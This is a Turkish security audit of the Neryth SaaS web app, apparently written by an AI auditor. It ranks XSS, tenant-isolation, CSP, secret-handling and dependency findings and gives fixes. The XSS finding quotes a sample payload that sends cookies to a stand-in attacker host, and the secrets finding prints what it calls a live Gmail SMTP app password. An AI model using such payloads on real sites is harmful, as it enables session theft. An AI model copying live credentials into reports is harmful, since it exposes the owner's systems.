# Neryth Security Audit — 6 Mayıs 2026

**Auditor:** Claude (Security Engineer mode)
**Hedef:** `https://app.neryth.com`, `https://admin.neryth.com`, `https://neryth.com`
**Branch / HEAD:** `v7` @ `9abd831`
**Yöntem:** Chrome DevTools (network, console, storage), curl + openssl, repo statik analizi (2 paralel agent: backend + frontend)
**Süre:** ~25 dk
**Kapsam:** Public attack surface (live), client-side runtime, response headers, auth/CSRF, kod statik incelemesi (no exploit denemesi, no DB erişimi, no DoS)

---

## Yönetici Özeti (TL;DR)

Neryth'in güvenlik temeli **iyi**: HSTS+preload, sıkı CSP, CSRF double-submit, JWT'nin localStorage'da olmaması, tenant-scoped Prisma, RBAC, rate limiting, TLS — hepsi yerinde. **Public sızıntı yok**, hassas endpoint'ler SPA fallback ile maskelenmiş, ürün açık deniz değil.

Ancak **2 P1 ve birkaç P2/P3 düzelmesi** gerekiyor:

| Öncelik | Sayı | Özet |
|---------|------|------|
| 🔴 P0 | 0 | Yok. Hiçbir bulgu acil ship-blocker değil. |
| 🟠 P1 | 2 | QR print popup XSS (admin-control'lü), backend cross-tenant fallback |
| 🟡 P2 | 6 | Localde plaintext env'lerde gerçek prod secret, CSP `connect-src https:`, console.log prod'da, SW uzun cache, RAG facility leak, AI ücret tüketimi |
| 🟢 P3 | 8 | Eski Express/Multer/pdf-parse, bcrypt rounds env okunmuyor, CAA/DNSSEC eksik, HSTS preload başvurusu yok, vb. |

**Verdiğim güven**: Tarayıcı tarafında Neryth, CMMS pazarında ortalamanın **belirgin üstünde**. Bulguların çoğu hardening — bir saldırgana saldırı vektörü açan şey **QR popup** ve **prod env dosyalarının lokal yaşam döngüsü**.

---

## Test Edilen / Edilmeyen Matrisi

| Kategori | Yöntem | Durum |
|----------|--------|-------|
| Response headers (CSP/HSTS/COOP/XFO/Permissions-Policy) | curl -I | ✅ |
| Cookies (Secure/HttpOnly/SameSite) | document.cookie + Set-Cookie inspect | ✅ |
| localStorage / sessionStorage / IndexedDB | JS exec | ✅ |
| Source maps / minification | curl + tail | ✅ |
| Service Worker source | curl /sw.js | ✅ |
| TLS handshake + cert chain + SAN | openssl s_client | ✅ |
| CORS Origin-reflection bypass | curl with bad Origin | ✅ |
| CSRF token enforcement (login POST) | curl POST without token | ✅ |
| Auth rate limit (login brute) | 8x failed attempts | ✅ |
| Common path probe (`/.env`, `/admin`, `/swagger`, `/metrics`, `/graphql` …) | 24 path scan | ✅ |
| Backend kod statik analizi (auth/RBAC/tenant/CSRF/secrets/deps) | sub-agent | ✅ |
| Frontend kod statik analizi (XSS/eval/postMessage/CSP/storage/console) | sub-agent | ✅ |
| TLS handshake → app.neryth.com → cert chain | openssl | ✅ |
| DNSSEC + CAA records | dig | ✅ |
| **Gerçek IDOR exploit (tenant atlama)** | — | ❌ ahlaksız + üretim |
| **DoS / load test** | — | ❌ üretim, kapsam dışı |
| **Authenticated brute-force kendi hesabıma** | — | ❌ kilitleme riski |
| **Veritabanı erişimi** | — | ❌ erişim yok |

---

## 🔴 P0 — Ship Blocker

**Yok.** Public-facing tarafta herhangi bir P0 bulgu tespit edilmedi.

> Not: Backend agent'ım `.env.neryth-prod` ve `backend/.env`'i ilk başta P0 işaretlemişti. Ben doğruladım — **ikisi de git history'de yok**, repo'da tracked değil, public servis edilmiyor (SPA fallback dönüyor). Sızıntı **yok**. Sadece local plaintext yaşam döngüsü P2-hardening konusu (aşağıda).

---

## 🟠 P1 — High Severity

### P1-1. QR Print popup'larında stored-input → DOM XSS

**Dosyalar:**
- `frontend/src/components/QRPrintSheet.tsx` (satır 84, 105, 110, 117)
- `frontend/src/components/QRCodeButton.tsx` (satır 73, 75–77)

**Kanıt (`QRPrintSheet.tsx:84-117`):**
```js
const printWindow = window.open('', '_blank', 'width=800,height=1000');
printWindow.document.write(`
  <html><head>
    <title>QR Labels - ${labelsData?.facility?.name || ''}</title>
    <script src="https://cdn.jsdelivr.net/npm/qrcode@1.5.4/build/qrcode.min.js"><\/script>
  </head><body>
    <h1>QR Labels — ${labelsData?.facility?.name || ''}</h1>
    <script>
      const labels = ${JSON.stringify(printLabels)};
      ...
```

**Risk:**
- `facility.name`, `printLabels[].name`, `entityName` doğrudan HTML'e enterpolasyon ile yazılıyor; **HTML escape yok**.
- `JSON.stringify(...)` `<script>` etiketinin içinde — bir parça adında `</script><img onerror=...>` kalıbı **inline `<script>` block'unu kırar**.
- Popup `about:blank` üzerinde `document.write` ile dolduruluyor; bu doküman backend'in `script-src 'self'` HTTP CSP'sini **miras almaz** (yeni doc, yeni context). Yani inline script bloğu ÇALIŞIR.
- `window.opener` set kaldığı için XSS, parent SPA'nın `localStorage` içeriğini (`auth-storage`, kullanıcı kimliği, companyId, role) okuyabilir.
- **Tetikleyici:** Tenant içinde MANAGER/ADMIN seviyesinde bir saldırgan tesis adını veya envanter parça adını `</title><script>fetch('https://atk/?'+document.cookie)</script>` olarak ayarlar; aynı tesisi yazdıran her kullanıcıda XSS patlatır.

**Remediation:**
1. Popup'ı `document.createElement` + `textContent` ile inşa et; `document.write` template kullanma.
2. Veya `<meta http-equiv="Content-Security-Policy" content="default-src 'self'; script-src 'self' https://cdn.jsdelivr.net 'unsafe-inline'">` popup HTML'inin başına koy (en azından CDN'i sıkılaştır).
3. JSON.stringify çıktısını `</` → `<\/` ile escape et: `JSON.stringify(printLabels).replace(/<\//g, '<\\/')`.
4. Açtıktan sonra `printWindow.opener = null` yaparak parent erişimini kes.
5. Tercihen `jsPDF` ile PDF üretip `URL.createObjectURL`'le yeni sekme aç — popup HTML şablonunu tamamen ortadan kaldır.

**Severity gerekçesi:** Tetikleyici düşük (admin-controllable tenant data), exploit medium (popup→opener→localStorage), impact high (auth state leakage + facility cross-talk).

---

### P1-2. CDN'den hash'siz `qrcode.min.js` (supply-chain riski + CSP zayıflatıcı)

**Dosya:** `frontend/src/components/QRPrintSheet.tsx:85`
```html
<script src="https://cdn.jsdelivr.net/npm/qrcode@1.5.4/build/qrcode.min.js"></script>
```

**Risk:** CDN compromise, `qrcode@1.5.4` paketinin retro-actively replace edilmesi, jsdelivr'ın MITM'i — hepsi popup içinde RCE'ye yol açar (P1-1 üstüne stack'lenir). `integrity="sha384-..."` SRI hash'i yok.

**Remediation:**
- `qrcode` paketini npm'e ekle ve Vite bundle'la (en temizi).
- CDN'de kalmak istiyorsan: `integrity="sha384-..." crossorigin="anonymous"` ekle.
- CSP `script-src` listesine `https://cdn.jsdelivr.net` eklemediğin sürece, popup'ta backend CSP miras alınmadığı için bu zaten çalışıyor — ama `qrcode.min.js`'in retro-active değişimine karşı korumasızsın.

---

### P1-3. (Backend) Cross-tenant login fallback `app.*` üzerinden tenant binding zayıflatıyor

**Dosya:** `backend/src/routes/auth.ts:135-156` ve `backend/src/middleware/auth.ts:99-124, 169-177`

**Kanıt (auth.ts:135-156, agent transcript'inden):**
```ts
// Tenant-scoped lookup miss durumunda:
const user = await prisma.user.findFirst({
  where: { email: identifier, deletedAt: null },
  orderBy: { createdAt: 'desc' }
});
// Sonra cookie'yi user.companyId ile set ediyor.
```

**Risk:** `app.neryth.com` tüm tenant'lar için ortak giriş kapısı (memory'deki `cross-tenant fix` notuyla bilinçli yapılmış). Ancak:
- Aynı email birden fazla tenant'ta varsa, kullanıcı en yeni hesaba düşer (sürpriz davranış).
- `req.tenantId` `app.*` subdomain'inde unset olduğu için, `auth.ts:169-177`'deki "JWT companyId, tenant'la match etmeli" kontrolü **devreye girmez**. Bir tenant-A'nın access token'ı `app.neryth.com` üzerinden tenant-A'nın verisine erişir — bu beklenen davranış AMA app.* fiilen "her tenant için endpoint" haline geliyor.
- Saldırgan değil, ama operasyonel bir **defense-in-depth zayıflığı**: documented "tenant isolation" sözleşmesi `app.*` üzerinde gevşek.

**Remediation:**
- `app.*` subdomain'i için strict-mode flag'i: yalnızca `slug.neryth.com` üzerinden tenant-scoped giriş zorunlu olsun, `app.*`'da fallback YALNIZCA email tek-bir-tenant'ta varsa çalışsın.
- Yahut `app.*` cookie'sine `X-Tenant-Hint` veya `subdomain claim` ekle, JWT ile cross-validate et.

---

## 🟡 P2 — Medium / Hardening

### P2-1. CSP `connect-src 'self' https: wss:` çok permissive

**Yer:** `index.ts:63` (helmet config) — response header doğrulandı.

**Risk:** Saldırgan SPA'da bir XSS çıkardığında (örn. P1-1 popup'tan parent'a sıçrarsa) **herhangi bir HTTPS endpoint'e** ve **herhangi bir WSS endpoint'e** veri eksfil edebilir. Şu anki CSP, exfiltration vektörünü kapatmıyor.

**Remediation:**
```
connect-src 'self' https://app.neryth.com https://admin.neryth.com wss://app.neryth.com
```
WebSocket gerçekten kullanılıyorsa adresi spesifik tut.

---

### P2-2. `backend/.env` ve `.env.neryth-prod` plaintext, gerçek prod secret içeriyor

**Doğrulama:**
- ✅ Git history'de **yok** (tracked değil): `git log --all -- .env.neryth-prod` boş.
- ✅ Public servis edilmiyor: `/.env`, `/.env.neryth-prod`, `/backend/.env` hepsi 200 ama içerik **SPA index.html** (Caddy fallback).
- ⚠️ Local diskte plaintext: `JWT_SECRET`, `POSTGRES_PASSWORD`, `OPENAI_API_KEY`, `CF_DNS_API_TOKEN`, `SMTP_PASS`, `B2_APPLICATION_KEY`, `SENTRY_DSN`.
- ⚠️ `backend/.env` içinde hâlâ gerçek Gmail SMTP app password (`avxd acxd icoa uudj`) ve placeholder `JWT_SECRET=dev-secret-change-in-production-...` aynı dosyada — eğer dev `.env` accidentally prod'a sync olursa, weak JWT secret + canlı SMTP relay kombinasyonu felaket.

**Risk:** Local dosya güvenliği = OS güvenliği seviyesinde. Disk imajı/yedek/file-share senkronu/Cowork agent erişimi → secret leak.

**Remediation:**
1. **Tüm prod secret'larını rotate et** (JWT_SECRET, POSTGRES, OPENAI, CF DNS token, SMTP, B2). Cowork ortamı bu dosyalara erişebilir, prensip olarak rotate etmek temiz.
2. Secret'ları **Doppler / Vault / 1Password Secrets Automation / AWS Secrets Manager**'a taşı; compose'a env injection olarak gelsin.
3. `backend/.env`'i tamamen `backend/.env.example`'a indir; gerçek SMTP password orada **olmasın**.
4. Cowork agent erişiminin nereye kadar olduğunu denetle (`.env*` glob'u explicit deny).

---

### P2-3. Console statements production bundle'ında (Vite default esbuild minifier `console.log` drop etmez)

**Dosya:** `frontend/vite.config.ts` — `build.minify` tanımı yok, default esbuild.
**Etki:** Frontend'de 42 `console.*` çağrısı (TenantDetail, WorkOrderDetail, syncEngine, sentry…). Production'da DevTools açan herkes görür → user/tenant ID, JWT prefix, API response sızıntısı potansiyeli.

**Remediation:**
```ts
// vite.config.ts
export default defineConfig(({ mode }) => ({
  esbuild: { drop: mode === 'production' ? ['console', 'debugger'] : [] },
  ...
}));
```

---

### P2-4. Service Worker `/sw.js` `Cache-Control: max-age=14400` (4 saat)

**Kanıt:** `curl -I https://app.neryth.com/sw.js` → `cache-control: max-age=14400`.

**Risk:** Service Worker güncellemeleri kullanıcı tarafında **4 saat** gecikebilir. Bir SW XSS düzeltmesi yayınlandıktan sonra her aktif kullanıcının taşıması 4 saat sürer. Best-practice: SW dosyası `Cache-Control: no-cache` veya `max-age=0, must-revalidate`.

**Remediation:** Caddy config'ine ekle:
```
@sw path /sw.js /workbox-*.js
header @sw Cache-Control "no-cache, no-store, must-revalidate"
```

---

### P2-5. `auth-storage` localStorage'da kullanıcı objesi var (token yok ama profil var)

**Kanıt:** `localStorage['auth-storage']` → `{state:{user:{id, email, companyId, role, ...}, isAuthenticated:true}}`. Token **yok** (✅ — agent doğrulattı, `authStore.ts:130-139` token persist etmiyor).

**Risk:** XSS olursa token zaten memory'de yetkilendirilemez (httpOnly refresh cookie + memory access token), o yüzden direkt impersonation **yok**. Ama email + companyId + role + rank exfil olur — phishing/social engineering için altın.

**Remediation:**
- User profile'ı session-only tut (memory + bir kez fetch), persist etme.
- Veya hassas alanları (email) persist'ten çıkar, sadece `id`/`name`/`role` tut.

---

### P2-6. AI endpoint'leri `requireRole('VIEWER')` — cost-burn vektörü

**Dosya:** `backend/src/routes/ai.ts:28, 83`

**Risk:** Bir tenant'ın VIEWER kullanıcısı (en düşük yetki) AI chat çağrılarını drenleyebilir; OpenAI fatura kabarır. `withRateLimit` + `AI_TOKEN_BUDGET_PER_DAY` koruması var ama per-tenant değil global. Kötü-niyetli VIEWER bir tenant'ın bütçesini dakikada tüketir.

**Remediation:**
- AI route'larını `requireRole('TECHNICIAN')` minimum yap (VIEWER'a izin verme).
- Per-user/per-tenant token quota: günlük 50K token gibi.

---

## 🟢 P3 — Low / Hygiene

| ID | Bulgu | Yer | Tek-cümlelik fix |
|----|-------|-----|------------------|
| P3-1 | `bcrypt.hash(..., 10)` hardcoded; env `BCRYPT_ROUNDS=12` okunmuyor | `auth.ts:701,768,899; personnel.ts:487,559,673` | `config.bcryptRounds` kullan |
| P3-2 | Express 4.18.2 — CVE-2024-29041 (open redirect), CVE-2024-43796 (path-to-regexp ReDoS) | `backend/package.json` | `express@^4.21` |
| P3-3 | Multer 1.4.5-lts.1 — CVE-2025-7338, CVE-2024-4068 DoS | `backend/package.json` | `multer@^2` ya da busboy direkt |
| P3-4 | `pdf-parse@1.1.1` unmaintained | `backend/package.json` | `pdf-parse-fork` veya pdf2json |
| P3-5 | Manual upload extension-only kontrol; MIME magic-byte sniff yok | `backend/src/routes/manuals.ts:27-35` | `file-type` paketiyle magic-byte kontrol (paket zaten dep'te) |
| P3-6 | Branding SVG upload kabul ediliyor — SVG XSS taşır | `backend/src/routes/branding.ts:41` | `Content-Disposition: attachment` veya sharp ile rasterize |
| P3-7 | `Refresh token revocation` in-memory map (single-container) | `authService.ts:29-48` | Redis SET with TTL |
| P3-8 | CSRF token login/logout'ta rotate edilmiyor | `csrf.ts:33-46` | Login response'da yeni token set |
| P3-9 | Backend 404'leri internal route adını sızdırıyor (`Route GET /xyz not found`) | `errorHandler` | Generic `Not Found` mesajı |
| P3-10 | HSTS preload directive var ama `hstspreload.org` listesinde değil | DNS / hstspreload.org submit | hstspreload.org'a başvur |
| P3-11 | DNSSEC + CAA records yok | DNS provider | `CAA "letsencrypt.org"` ve DNSSEC enable |
| P3-12 | Login `password.length` upper bound yok (>72 byte bcrypt CPU DoS) | `auth.ts:69` | `.isLength({min:8,max:128})` |
| P3-13 | Origin-Agent-Cluster sadece `/api/*` response'ta var, statik HTML'de yok | Caddy header config | Tüm response'lara genişlet |
| P3-14 | `admin.neryth.com` HSTS `preload` directive eksik (apex'te var) | Caddy config | `includeSubDomains; preload` ekle |

---

## ✅ İyi Yapılan Şeyler

Audit'in adil olması için: aşağıdakiler **doğru kurulmuş**:

- **HSTS** `max-age=63072000; includeSubDomains; preload` (2 yıl).
- **CSP** sıkı: `default-src 'self'`, `script-src 'self'` (no `unsafe-inline`/`unsafe-eval`), `frame-src 'none'`, `object-src 'none'`, `base-uri 'self'`, `form-action 'self'`, `upgrade-insecure-requests`.
- **X-Frame-Options: DENY**, **X-Content-Type-Options: nosniff**, **Referrer-Policy: strict-origin-when-cross-origin**.
- **Permissions-Policy: camera=(), microphone=(), geolocation=()**.
- **CSRF**: `csrf-token` cookie `Secure; SameSite=Strict; Max-Age=86400`; backend `CSRF token missing` ile clean reject; double-submit pattern.
- **CORS**: Origin reflection bypass denemeleri (evil.com, null, app.neryth.com.evil.com) **hepsi reddedildi** — `Access-Control-Allow-*` header'ı dönmedi.
- **Token storage**: JWT `localStorage`'da DEĞİL (memory + httpOnly refresh cookie pattern). XSS = direct hijack DEĞİL.
- **Rate limiting**: Auth 20/15min (test edildi: 8 deneme = remaining 19→12), genel 500/15min.
- **TLS**: Let's Encrypt E8, wildcard `*.neryth.com`, valid until 23 Jul 2026, modern cipher suites.
- **Public path probe**: `/.env`, `/.git/config`, `/admin`, `/swagger`, `/metrics`, `/server-status`, `/graphql` → hepsi SPA fallback (HTML, gerçek leak yok).
- **Source maps prod'da YOK** (`/assets/*.js.map` 200 ama HTML — yani map dosyası şipşak yok).
- **Service Worker** Workbox standart — özel kod yok, beklenmedik fetch handler yok.
- **`robots.txt`** mevcut ve `noindex, nofollow` ile uyumlu.
- **Sentry** PII redaction aktif (Authorization, Cookie header'ları strip ediliyor).
- **Frontend**: 0 `dangerouslySetInnerHTML`, 0 `eval`/`new Function`, 0 `postMessage` listener, 0 `innerHTML` ile string interpolation, tüm `target="_blank"` `rel="noopener noreferrer"`.
- **Tenant-scoped Prisma** kullanılıyor, `prisma` direkt çağrı az (login fallback hariç P1-3'te belirtildi).
- **god-session impersonation** ayrık, JWT type discrimination var.
- **i18n** React JSX auto-escape (escapeValue:false güvenli çünkü key HTML olarak render edilmiyor).

---

## Önerilen Sprint Sırası

**Bu hafta (P1):**
1. `QRPrintSheet.tsx` + `QRCodeButton.tsx` — popup'ı `createElement`/`textContent` ile yeniden yaz, `qrcode` paketini bundle'la, `printWindow.opener=null`.
2. `auth.ts:135-156` — cross-tenant fallback'ı sadece `app.neryth.com` ana giriş için sınırla, `slug.neryth.com` üzerinde strict.

**Bu sprint (P2):**
3. Vite `esbuild.drop:['console','debugger']` prod build için.
4. CSP `connect-src` adres-spesifik tut (`'self'` + bilinen API host'ları).
5. Backend prod secret'ları **rotate et** + Doppler/Vault'a taşı.
6. Caddy SW `Cache-Control: no-cache` override.
7. AI route minimum role TECHNICIAN; per-tenant günlük token bütçesi.
8. `auth-storage` user object'ten email çıkar.

**Backlog (P3, gelecek sprint):**
9. Express, Multer, pdf-parse upgrade.
10. bcrypt rounds env okumaya bağla.
11. Refresh token Redis SET (horizontal scale ön hazırlık).
12. CSRF token login/logout rotate.
13. Generic 404 mesajı.
14. CAA + DNSSEC + HSTS preload submission.
15. Manual upload magic-byte kontrol.
16. Branding SVG attachment-only servis.

---

## Sonuç

Neryth'in **public attack surface'i hijack-açık değil**. Live şu an istismar edilebilir bir P0 yok. Ancak P1-1 (QR popup XSS) tenant-içi bir admin tarafından tetiklenebilen, parent SPA storage'ını sızdırabilen gerçek bir açık — bu **bu hafta** kapatılmalı. P2'ler hardening: prod-grade SaaS olmak istiyorsan secret'ları rotate edip Doppler'a taşımak ve `connect-src` ile console.log'u sıkmak şart. P3'ler dependency hijyen + DNS posture — sprint'e dağıt.

Tarayıcı denetiminden çıkan en güzel haber: **token localStorage'da değil, CSRF düzgün, CSP sıkı, CORS allowlist doğru, HSTS preload-ready, tenant-scope Prisma çalışıyor**. CMMS pazar segmenti için bu, üst-yüzde-onluk security posture demek.

— Audit done. Geri bildirim/itiraz için her bulgunun başlığında dosya:satır kanıtı verilmiş; talep edersen her birini canlı tarayıcıdan tekrar gösterebilirim.
